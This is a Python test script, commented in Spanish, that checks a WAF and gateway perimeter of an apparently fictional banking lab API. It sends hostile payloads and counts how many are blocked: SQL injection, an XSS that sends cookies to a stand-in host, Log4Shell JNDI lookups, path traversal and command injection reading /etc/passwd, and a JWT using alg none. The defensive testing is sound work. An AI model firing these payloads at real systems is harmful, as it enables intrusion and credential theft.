"""Pruebas del WAF (ModSecurity + OWASP CRS) y del perímetro del gateway."""
import argparse
import json

import lab_cliente as lc

CARGAS = [
    ("Inyección SQL en parámetro", "GET", "/v1/cuentas/1/movimientos?pagina=1%27%20OR%20%271%27=%271&tamano=10", None, {}),
    ("Inyección SQL UNION", "GET", "/v1/cuentas?id=1%20UNION%20SELECT%20usuario,dpi_mask%20FROM%20clientes--", None, {}),
    ("XSS en cuerpo JSON", "POST", "/v1/transferencias", {"cuenta_origen_id": 1, "cuenta_destino": "ATL-2002-0001", "monto": 1,
                                                          "concepto": "<script>document.location='//x.example/'+document.cookie</script>"},
     {"Idempotency-Key": "waf-xss-000000000001"}),
    ("Recorrido de rutas", "GET", "/v1/cuentas/..%2f..%2f..%2fetc%2fpasswd", None, {}),
    ("Log4Shell en cabecera", "GET", "/v1/cuentas", None, {"X-Api-Version": "${jndi:ldap://x.example/a}"}),
    ("Inyección de comandos", "GET", "/v1/cuentas?filtro=;cat%20/etc/passwd", None, {}),
    ("Escáner automatizado (User-Agent)", "GET", "/v1/cuentas", None, {"User-Agent": "sqlmap/1.8"}),
    ("PV-01 tamaño de página excesivo", "GET", "/v1/cuentas/1/movimientos?tamano=5000", None, {}),
    ("PV-02 JWT alg none", "GET", "/v1/cuentas", None, {"Authorization": "Bearer eyJhbGciOiJub25lIn0.eyJzdWIiOiJ4In0."}),
]
PERIMETRO = ["/admin/master/console/", "/realms/master/protocol/openid-connect/token", "/realms/atitlan/account",
             "/metrics", "/docs", "/openapi.json", "/.env"]


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--salida", required=True)
    a = ap.parse_args()
    s = lc.sesion()
    tok = lc.iniciar_sesion("carla")["access_token"]
    filas = []
    print("== WAF ==")
    for nombre, metodo, ruta, cuerpo, cab in CARGAS:
        cab = dict(cab)
        r = lc.api(s, metodo, ruta, None if "Authorization" in cab else tok, json=cuerpo, headers=cab)
        filas.append({"prueba": nombre, "ruta": ruta[:60], "estado": r.status_code})
        print(f"{r.status_code}  {nombre:36} {metodo} {ruta[:70]}")
    print("\n== Perímetro (rutas no publicadas) ==")
    for ruta in PERIMETRO:
        r = s.get(lc.BASE + ruta, allow_redirects=False)
        filas.append({"prueba": "perímetro", "ruta": ruta, "estado": r.status_code})
        print(f"{r.status_code}  {ruta}")
    r = s.get("http://localhost:8080/v1/cuentas", allow_redirects=False, verify=False)
    print(f"\nHTTP en claro :8080 → {r.status_code} Location={r.headers.get('Location')}")
    waf = sum(1 for f in filas[:len(CARGAS)] if f["estado"] == 403)
    rechazadas = sum(1 for f in filas[:len(CARGAS)] if f["estado"] in (400, 401, 403, 422))
    print(f"Cargas maliciosas bloqueadas por el WAF (403): {waf}/{len(CARGAS)}; "
          f"rechazadas en total (gateway, WAF o validación): {rechazadas}/{len(CARGAS)}")
    json.dump(filas, open(a.salida, "w", encoding="utf-8"), ensure_ascii=False, indent=2)


if __name__ == "__main__":
    main()
